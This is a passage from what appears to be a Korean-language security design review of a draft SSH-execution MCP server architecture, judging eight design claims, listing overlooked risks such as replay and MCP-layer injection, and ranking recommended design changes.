초안 0-3 인지. 어댑터 인터페이스(`SshAdapter`) 가 얇으면 교체 가능 — 이 이음매는 초안에 이미 있음. **유지할 관찰**.

### O6. 출력 상한 숫자 미지정

truncate 단계만 있고 기본 바이트·문자 정책 없음. 경미. 슬라이스 1 에 상수 하나면 됨.

---

## 주장별 판정 (8개: 유지 / 조건부 / 반증됨 + 한 줄 근거)

| # | 주장 (초안 §5) | 판정 | 한 줄 근거 |
|---|---|---|---|
| 1 | `Vetted` 로 미검사 Intent 실행이 **컴파일 타임에 불가능** | **반증됨** | `as Vetted`, JSON 재주입, 제네릭 캐스트, 제2 construction site 로 타입 브랜드 우회 가능; 런타임 토큰 없음 |
| 2 | cwd/env 가 Intent 필드라 C2 계열이 **원리적으로 없다** | **조건부** | 로컬 문자열 접합 우회(C2)는 차단 가능; 원격 셸 glob/tilde/PATH/SFTP realpath/timeout/상태는 Intent 밖 |
| 3 | `resolve` 단일 함수로 C1이 **구조적으로 제거** | **조건부** | 이중 해석 함수 형태는 제거; 캐시·유니코드·정규화·제2 호출 사이트·stale snapshot 은 동일 결함군 |
| 4 | `register.ts` policy 필수로 C3가 **컴파일 에러** | **조건부** | 메타 *누락* 은 컴파일에서 잡힘; `tier:'none'`·허위 extract·핸들러 직접 SSH 는 타입만으로 안 막힘 |
| 5 | core 가 MCP 를 몰라 SDK v2 리스크가 mcp-server 에 **격리** | **조건부** | 도메인/테스트 격리는 성립; 승인(elicitation)·전송 장애는 제품 보안 UX에 직접 영향, "리스크 소멸" 은 과장 |
| 6 | 이음매 7개 교체만으로 엔터프라이즈, **구조 변경 불필요** | **반증됨** | 풀·자격증명·known_hosts·감사 파티션·승인 라우팅에 tenant 차원 상태 키가 필요 — 매개변수 추가 이상의 구조 |
| 7 | 키/agent 전용이라 비밀번호 유출 취약점 클래스가 **원천 부재** | **조건부** | 비밀번호 *인증* 경로 클래스 제거는 참; agent/키파일/감사/다운로드 시크릿 클래스는 잔존 |
| 8 | Principal 을 전 계층이 받으므로 멀티테넌시 시 **시그니처 변경 없음** | **조건부** | 함수 인자에 principal 을 유지하는 것은 가능; 위조 가능한 로컬 principal·상태 키 미포함이면 시그니처만으로는 테넌시 불성립 |

---

## 내가 놓쳤을 수 있는 것

1. **원격 강제 명령·관리자 정책**: `ForceCommand`, `authorized_keys` 의 `command=`, SELinux/AppArmor 가 클라이언트 Intent 와 실제 실행을 더 어긋나게 함. 감사 "무엇이 돌았는가" 의 상한.
2. **인증서 사용자 인증 / 호스트 인증서**: 키 전용 결정과 별개로 `ssh-cert` 경로, `@cert-authority` 검증 구현 비용. 엔터프라이즈에서 흔함.
3. **시간·재생 공격**: grant/elicitation 응답, inventory 서명, 감사 체인의 클럭 스큐. Grant 미작성 구간에 숨은 전제.
4. **동시 다발 툴 호출**: 동일 principal 이 호스트 A·B 에 병렬 exec — 풀 경합, 감사 순서, taint 세션 순서. 파이프라인이 요청 단위라 전역 순서 정의 없음.
5. **MCP 계층 주입**: `structuredContent` / text 이중 채널, roots 밖의 파일, 서버 instructions 위조. core 밖이지만 제품 경계.
6. **법적·컴플라이언스 감사**: 해시 체인 JSONL 이 규제 증거력을 갖는지(키 관리, 독립 보관, 시간 스탬프 TSA). 연구 B12.
7. **윈도우 OpenSSH / PowerShell**: 인용 모델이 posix-single 과 무관. 대상 호스트가 Windows 면 F1 의 quoteStyle 분기가 필수. 초안 로컬은 Windows 11 이나 원격 매트릭스 미기입.
8. **ssh2 버스 팩터·미릴리스 master**: Pageant 제거 등(연구 §5-6). 어댑터 추상화 우선순위.
9. **이 리뷰 자체의 한계**: 초안에 데이터 흐름·Grant·정책 문법이 없어 "미작성" 영역을 공격할 때 가정에 의존했다. Grant TTL 이 이미 바이트 단위 바인딩으로 설계 중이었다면 F7 grant 재생은 완화된다 — **그 경우 해당 한 줄만 기각** 하면 된다.
10. **긍정적 오판 가능성**: 단일 파이프라인·Intent 필드화·필수 policy 메타·키 전용·hostVerifier 필수 인지는 레퍼런스 Critical 을 반복하지 않을 **올바른 씨앗** 이다. 이 문서의 반증은 "씨앗이 틀렸다" 가 아니라 **"주장 강도가 씨앗을 초과한다"** 와 **"와이어는 문자열이다"** 에 집중한다.

---

### 설계 변경 우선순위 (요약)

1. **F1**: 정책·감사·실행의 동치 단위를 `wireCommand`(단일 인용 조립 결과) 로 재정의. "no shell" 수사 폐기.  
2. **F2+F5**: `Vetted` 런타임 토큰 + brand 부여 단일 사이트 + policy 메타 폐쇄 유니온.  
3. **F7**: Grant 바이트 바인딩, policy/inventory epoch, truncate→taint, audit.end 실패 의미론, 서버 타임아웃.  
4. **F6**: 모든 상태 이음매에 `tenantId` 키 차원. Principal 은 인증에서만 생성.  
5. **F8**: known_hosts 파서 범위·exit-signal·cwd 인코딩 규칙을 슬라이스 1 명세에 고정.

끝.
